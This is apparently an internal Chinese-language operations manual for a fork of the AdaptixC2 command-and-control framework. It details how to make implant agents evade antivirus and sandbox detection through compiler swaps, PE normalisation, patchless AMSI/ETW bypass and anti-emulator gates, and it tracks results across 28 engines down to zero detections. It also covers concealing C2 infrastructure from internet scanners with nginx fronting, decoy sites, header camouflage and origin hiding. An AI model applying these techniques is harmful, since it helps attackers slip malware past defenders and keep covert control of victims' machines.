# OPERATIONS —— 运维 / 规避 / 排障手册（合并版）

> 原来分散在 STATUS.md、MSE-EVASION.md、SIGNATURE-EVASION.md、BUILD-TOOLCHAIN.md、
> deploy/HARDEN-EXPOSURE.md 的内容都并到这里。仓库只保留三个文档：
> **README.md**（是什么）、**FORK-DELTA.md**（与官方差异，合并上游前必读）、**本文**（怎么用/怎么查）。

---

## 1. 一页速查

| 能力 | 状态 | 在哪 |
|---|---|---|
| agent 代码对象由 **clang** 编译 | 已修复并验证 | CI `.github/workflows/build.yml` |
| config.cpp 由 clang 编、**mingw g++ 链接** | 已修复并验证 | `pl_main.go`（Compiler/Linker 分离） |
| 产物零外部 DLL（KERNEL32 + msvcrt） | 已修复并验证 | `pl_main.go`（`-nodefaultlibs` + `crt.cpp` 胶水） |
| PE 归一化（RICH/段名/时间戳/校验和） | 已修复并验证 | `penorm.go` |
| 反模拟器 / WaitReason / patchless AMSI+ETW | 已修复并验证 | `MainAgent.cpp`、`WaitMask.cpp`、`Evasion.cpp` |
| 28 引擎沙盒：仅 Baidu 通用启发式 | 已修复并验证 | §3 实测表 |
| syscall stub 不再"改保护为 RX" | 已修复并验证 | `Syscalls.cpp` |
| teamserver 响应头伪装 / 证书字段 / 高位端口 | 已修复并验证 | `connector.go`、`install.sh` |
| nginx 前置 + 诱饵站 + 扫描器 UA 过滤 | 已验证配置 | `deploy/nginx-c2.conf` |
| 睡眠掩码（`.maskdata` 自引用） | 已知问题，未启用 | `WaitMask.cpp`（函数保留） |
| 踩踏池承载 COFF | 已知问题（REL32 跨 >4GB） | `Stomper.cpp`，用 `-DSTOMP_BOF` 隔离 |
| JARM/JA3S 仍为 Go TLS | 已知问题 | 需 teamserver 前再挂 nginx |

---

## 2. 构建链路（谁编什么）

```
┌─ CI（构建服务端时）────────────────────────────────────────────┐
│ make -C src_beacon CXX_X64="clang++ --target=x86_64-w64-windows-gnu" │
│   → dist/objects_http/*.o   ← **代码骨架在这里被换成 clang**        │
└───────────────────────────────────────────────────────────────┘
┌─ 运行时（客户端点"生成 agent"）─────────────────────────────────┐
│ 1. config.cpp   : clang++ --target=… -fno-exceptions             │
│ 2. 链接         : mingw g++ -nodefaultlibs + CRT 胶水             │
│ 3. PE 归一化    : RICH / 段名 / 时间戳 / 校验和                    │
└───────────────────────────────────────────────────────────────┘
```

关键认知（踩过很久才对齐）：extender 运行时**只编 config.cpp**，其余对象是服务端构建期产物。
所以"运行时把链接器换成 clang"是无效的，必须在 CI 用 clang 编对象。

**产物指纹**（一眼辨真伪）：

| 产物 | 大小 | 段数 | 依赖 |
|---|---|---|---|
| 真 clang | ~120 KB | 10（`.text .data .rdata .didat .pdata .gfids .bss .00cfg .CRT .tls .reloc`） | KERNEL32 + msvcrt |
| gcc 对象 | ~120 KB | 11（含 `.rodata`、重复 `.pdata`） | + libstdc++-6.dll（**Windows 没有**） |
| clang 链接 + UCRT | ~141 KB | 5 | api-ms-win-crt-*（Win7 需 KB2999226） |

build log 里两条判据：

```
[*] Compiler: clang++ (clang=true) → Linker: x86_64-w64-mingw32-g++
[*] Payload: 120320 bytes, sections=10, compiler=clang++
```

### 2.1 构建矩阵

```powershell
# 本地（Windows + msys2）
tools\build-beacon-local.ps1 -Transport http -Arch x64 -Format Exe            # gcc
tools\build-beacon-local.ps1 -Transport http -Arch x64 -Format Exe -Clang    # clang
tools\build-beacon-local.ps1 -Transport http -Arch x64 -Format Exe -IatHiding # 空导入表

# 服务端生成时的开关
export HELMD_FORCE_GCC=1     # 强制 gcc（家族特征会回来）
export HELMD_STRICT_CLANG=1  # 不是 clang 就直接构建失败
```

### 2.2 工具链依赖（Linux）

```bash
sudo apt install -y clang binutils-mingw-w64 \
     gcc-mingw-w64-x86-64-posix g++-mingw-w64-x86-64-posix python3
sh tools/check-mingw-toolchain.sh          # 部署前自检（与 extender 探测逻辑一致）
```

组件—报错对照：

| 缺什么 | 报错 |
|---|---|
| mingw 导入库 | `undefined reference to MessageBoxA` |
| mingw 的 ld（用了 lld） | `unknown file type`（COFF） |
| `-L/usr/<triple>/lib` | `cannot find -lkernel32` |
| gcc 运行时目录 | `cannot find -lstdc++` / `-lgcc` |
| `-lucrt` | `undefined reference to __acrt_iob_func` |
| `-lkernel32 …`（`-nodefaultlibs` 后） | `__imp_Sleep` / `__imp_VirtualQuery` … |
| 静态 libstdc++ 或自带胶水 | 产物导入 `libstdc++-6.dll`（沙盒"依赖缺失"） |

---

## 3. agent 侧特征与沙盒实测

### 3.1 为什么换 clang 效果这么大

家族检出（MSE `!MTB`、卡巴 `HEUR:…AdaptixC2.a`、IKARUS、ESET、GDATA、OneStatic）看的是**代码骨架相似度**，
而所有厂商建库的 AdaptixC2 参考样本**全是 mingw g++ 编的**。换编译器后指令选择、寄存器分配、函数布局、
`.pdata` 条目、常量池合并全变 → 相似度断崖下降。行为层没动，换的是静态身份。

### 3.2 实测记录（28 引擎）

| 轮次 | 检出 | 备注 |
|---|---|---|
| gcc + 静态全手段 | 5 | MSE/ESET/IKARUS/GDATA/OneStatic |
| clang v1 | 2 | OneStatic + Baidu 通用 |
| clang v2（去掉 `amsi.dll` / `\\.\pipe\` 明文） | 1 | 仅 Baidu 通用启发式 |
| clang + PE 归一化 + 无外部 DLL + 段名去 mingw 痕迹 | **0** | 判定 unknown（好结果） |

### 3.3 行为层三条命中及处理

| 沙盒报告 | 是否我们的 | 处理 |
|---|---|---|
| 改非系统内存为 `PAGE_EXECUTE_READ` | ✅ 是（syscall stub 先 RW 再 RX） | 改踩踏池或一次性 RWX，不再有保护变更 |
| `NtQueueApcThread` 自身线程注入 | ❌ 代码里 0 调用点、0 导入 | 判定为沙盒仪器化；如需证实可做 `-DNO_SYSCALL_STUB` 对照 |
| `POST 无 referer + 连 IP` | ✅ listener 配置 | 开 SSL + 用域名（或 CF 橙云端口回程） |

### 3.4 单 EXE 现有能力栈

| 层 | 手段 | 开关 |
|---|---|---|
| 唯一化 | 每构建随机 API 哈希种子（含 Syscalls 哈希修复） | 生成器自动 |
| 反分析 | 反模拟器门（TSC 确定性 + mpengine 预算烧穿） | `-DNO_ANTI_EMU` |
| 行为 | `WaitReason=UserRequest`（`NtWaitForSingleObject`） | `-DNO_WAITREASON_MASK` |
| 行为 | patchless AMSI/ETW（VEH + DR0/DR1，零字节修改） | `-DLEGACY_AMSI_BYTEPATCH` / `-DNO_AMSI_ETW_PATCH` |
| 静态 | 去家族明文、IAT 伪装（gcc 分支）、PE 归一化、段名归一 |

---

## 4. 服务器部署

### 4.1 install.sh（一条命令）

```bash
tar -xzf AdaptixServer-Linux.tar.gz && cd ./
chmod +x install.sh && sudo ./install.sh
```

流程：**1/3 环境探测**（python3 / 二进制 / openssl / clang 交叉链端到端编 PE / 端口占用）
→ **2/3 证书**（① 已有证书：输入 `.cer` + `.key`，做配对校验；② 自签 397 天）
→ **3/3 配置**（监听端口、团队密码，回车保持；`only_password: true`）
→ **附加：暴露面检查**（teamserver 是否绑 0.0.0.0、对外端口清单、自签 CN=localhost 警告）
→ **附加：systemd 服务**（是否开机自启；可选"证书变化自动重启"→ `adaptix-cert.path`）
→ 启动（装成服务则直接退出并打印 `systemctl status/journalctl/restart`）

参数：`--no-start` / `--probe-only` / `--yes` / `--cert=<路径|selfsigned>` / `--key=<路径>`

### 4.2 证书续期自动生效（acme）

```bash
acme.sh --install-cert -d <域名> \
  --key-file       /root/go/Adaptix/server.rsa.key \
  --fullchain-file /root/go/Adaptix/server.rsa.crt \
  --reloadcmd     "systemctl restart adaptix"
```

或启用 `adaptix-cert.path`（`install.sh` 里选 Y）——`server.rsa.crt/key` 一变就 restart。

### 4.3 端口分层（反扫描的核心）

| 位置 | 端口 | 谁 |
|---|---|---|
| 公网 | 443 | nginx（真证书 + 诱饵站 + beacon 转发） |
| 公网 | 80 | nginx → 301 |
| 本地 | 127.0.0.1:8443 | Adaptix HTTP listener（SSL 不勾，TLS 由 nginx 做） |
| 公网（或安全组白名单） | 高位随机（如 39127） | teamserver（客户端直连，端点改随机路径） |

`profile.yaml` 相关项：`interface`、`port`、`endpoint`、`cert`、`key`。

---

## 5. 反扫描（别让新 IP 再被收录）

扫描器看什么 → 我们怎么做：

| 维度 | 对策 |
|---|---|
| 开放端口 | 只开 80/443；listener 与 teamserver 绑本地/白名单；避开 50050/8443/8080 |
| TLS 证书 | 真证书（acme/LE）；自签也要 CN=域名 + SAN + 397 天 |
| JARM/JA3S | listener 前面挂 nginx（指纹变 nginx/OpenSSL） |
| HTTP 头 | `camouflageMiddleware` 给 teamserver 补 `Server: nginx/1.24.0` + 常规安全头 |
| 响应语义 | 非 beacon 请求落静态诱饵站；扫描器 UA → `return 444` |
| 路径枚举 | 端点改随机；C2 路径只接受「POST + 心跳头」 |
| 域名/IP | 新 IP 先查 shodan/censys/fofa/quake；CF 橙云 + Origin Rule 端口回程隐藏源站 |

nginx 前置（`deploy/nginx-c2.conf` + `deploy/snippets/c2-proxy.conf`）：

```nginx
map "$request_method:$http_x_request_id" $c2_is_beacon { "~^POST:.+$" 1; }
if ($c2_scanner_ua = 1) { return 444; }
location = /api/v1/status {
    if ($c2_is_beacon = 0) { rewrite ^ /decoy-404 break; }
    proxy_pass http://adaptix_listener;   # 127.0.0.1:8443
}
```

部署后自检：

```bash
nmap -Pn -p 1-10000 --open <VPS_IP>       # 只应有 80/443
curl -sk https://<域名>/ -I               # Server: nginx
curl -sk https://<域名>/wp-admin -o /dev/null -w '%{http_code}\n'   # 404（诱饵）
python tools/pe_deps.py agent.x64.exe     # 依赖只有 KERNEL32+msvcrt
```

---

## 6. 排障速查

| 症状 | 原因 | 处理 |
|---|---|---|
| agent 启动即退、0 请求 | `ApiDefines.h` 种子与二进制不匹配 | 看 build log `API hash seed: N`；重编或对齐 |
| `Payload: … sections=11, ~120KB` 且被家族检出 | 对象是 gcc 编的 | 确认 CI 用 clang 编对象（`agent objects: clang`） |
| 沙盒"依赖 DLL 缺失无法分析" | 导入 `libstdc++-6.dll` 或 UCRT | `python tools/pe_deps.py` 确认；用 v1.2-88+ 的链接方式 |
| `bof: rel32 out of range` | 段与 mapFunctions 相距 >4GB | 别用踩踏区放 COFF |
| `BOF_ERROR_SYMBOL` | `$` 导入在目标模块无此名 | 用 `KERNELBASE$`（loader 有跨模块兜底） |
| 命令发了、无回显、agent 存活 | BOF 打印链路 | 用副作用判成败；或 dbg 版看 `agent_crypto.log` |
| terminate 后会话仍在线 | 只标记不删除 | `/agent/remove` |
| Linux 上 `cannot find -lkernel32` | 缺 `-L` | `sh tools/check-mingw-toolchain.sh` |
| `ld.lld: unknown file type` | 用了 ELF lld | `-fuse-ld=/usr/bin/<triple>-ld` |
| 服务起不来 | 端口被手动实例占用 | `install.sh` 已 pkill；或 `systemctl restart adaptix` |

---

## 7. 还差什么（按投入产出）

| 项 | 现状 | 下一步 |
|---|---|---|
| 睡眠掩码 | 代码在，未启用（自引用会崩） | 把登记表放进 `__attribute__((section(".maskdata")))` 并排除 |
| PIC stager 走踩踏池 | `StompExec` 就绪，缺载荷 | 写自带 PEB 遍历 + 间接系统调用的 PIC |
| 合成 `.pdata` | 未做 | 本地定义 `UNWIND_INFO`/`RUNTIME_FUNCTION`，按 image base 换 RVA |
| fiber / 线程池替代 `CreateThread` | 未做 | `ConvertThreadToFiber` / `TpAllocWork` |
| callstack 伪造 | 未做 | 多模块 `FF D3` gadget 池 |
| JARM/JA3S（teamserver） | Go TLS | teamserver 前再挂一层 nginx |

---

## 8. 提交与 CI 约定（长期有效）

- **不要每改一处就 push**：一次推送至少合并 **3 个以上**实质改动。
  每次 push 到 `main` 都会触发完整构建（Win/Linux 客户端 + 服务端），通过后还会自动生成
  一个新 Release（`v1.2-<run_number>`），刷屏且浪费 CI 时间。
- **例外**：大阶段性节点且必须用**真实二进制**验证时（生成 agent 丢沙盒、跑 `install.sh` 验证证书/
  systemd、端到端编 Windows PE），立刻推送并打 tag。
- 纯文档改动已由 `paths-ignore` 挡住（`**.md` / `docs/**` / `LICENSE*` / 图片），不触发 CI；
  但仍不需要为文档单独推送，攒到下一次实质改动一起推。
- **打 tag 一定触发构建**（不受 `paths-ignore` 影响）→ tag 只用在"要出可下载产物"的节点。
- 交付前必跑的三条自查（任一不通过就不要 push）：

```bash
python tools/pe_deps.py <agent.exe>        # 依赖只有 KERNEL32+msvcrt
python tools/sig_audit.py <agent.exe>      # RICH 有、段名无 .rodata/.idata
sh tools/check-mingw-toolchain.sh          # Linux 上 clang 交叉链齐全
```
---

## 9. 同一 exe「A 机能上线、B 机不能」怎么排查

先用脚本一次性出判定表（只读、不联网扫描）：

```powershell
powershell -ExecutionPolicy Bypass -File tools/agent-triage.ps1 `
    -AgentPath C:\Users\x\Desktop\agent.x64.exe `
    -Callback <域名>:<端口>            # 例如 c2.1q.l.cd:8443
```

六项检查：样本本体（大小/哈希/段/导入 DLL）→ 进程能否起（含退出码含义）→ 杀软是否动手
（Defender 事件日志 + 已注册 AV）→ DNS/TCP/代理 → 虚拟化状态（反模拟器误判风险）→ 结论。

### 判定矩阵

| 现象 | 最可能原因 | 处理 |
|---|---|---|
| 进程秒退，退出码 `0xC0000135` | 缺 DLL（UCRT 或 `libstdc++-6.dll`） | `python tools/pe_deps.py` 确认；换 v1.2-88+ 产物 |
| 进程秒退，`0xC0000005` / `0xC0000409` | 崩溃 / 被反模拟器门或杀软 `TerminateProcess` | 用 `-NoAntiEmu` 构建做对照；看 Defender 记录 |
| 进程存活但不上线 | 连不出去（DNS/代理/防火墙/端口） | 第 4 项 FAIL 就是它；`curl -sk https://<域名>:<端口>/<uri> -d AAAA` 对照 |
| 进程存活、TCP 通、仍不上线 | 服务端侧问题 | 服务端 `ss -lntp` 看端口是否真绑上；`tcpdump -ni any port <端口>` 看请求有没有到 |
| 只在装了杀软的机器失败 | AV 拦截（不报毒也拦） | 换签名/白加黑宿主；同机别反复试（会被拉黑） |
| 只在虚拟机失败 | 反模拟器门误判（TSC/Hyper-V） | `tools\build-beacon-local.ps1 ... -NoAntiEmu` 出对照版验证 |

### 常用的三条对照实验（一次只改一个变量）

```powershell
# ① 关反模拟器门（验证是否误判）
tools\build-beacon-local.ps1 -Transport http -Arch x64 -Format Exe -Clang -NoAntiEmu

# ② 换非 clang 构建（验证是否与代码骨架/CRT 有关）
tools\build-beacon-local.ps1 -Transport http -Arch x64 -Format Exe

# ③ 最短网络路径（在失败机器上直接打服务端）
curl.exe -sk -X POST https://<域名>:<端口>/api/v1/status -H "X-Request-Id: test" -d AAAA -o NUL -w "%{http_code}\n"
```

服务端侧对称检查（区分「请求到达但被丢」与「根本没到」）：

```bash
ss -lntp | grep -E ':<端口>'                 # 端口真的在 LISTEN？
tcpdump -ni any port <端口> -c 20            # 失败机器重试时是否看到 SYN
journalctl -u adaptix -f                     # 若已装成服务
```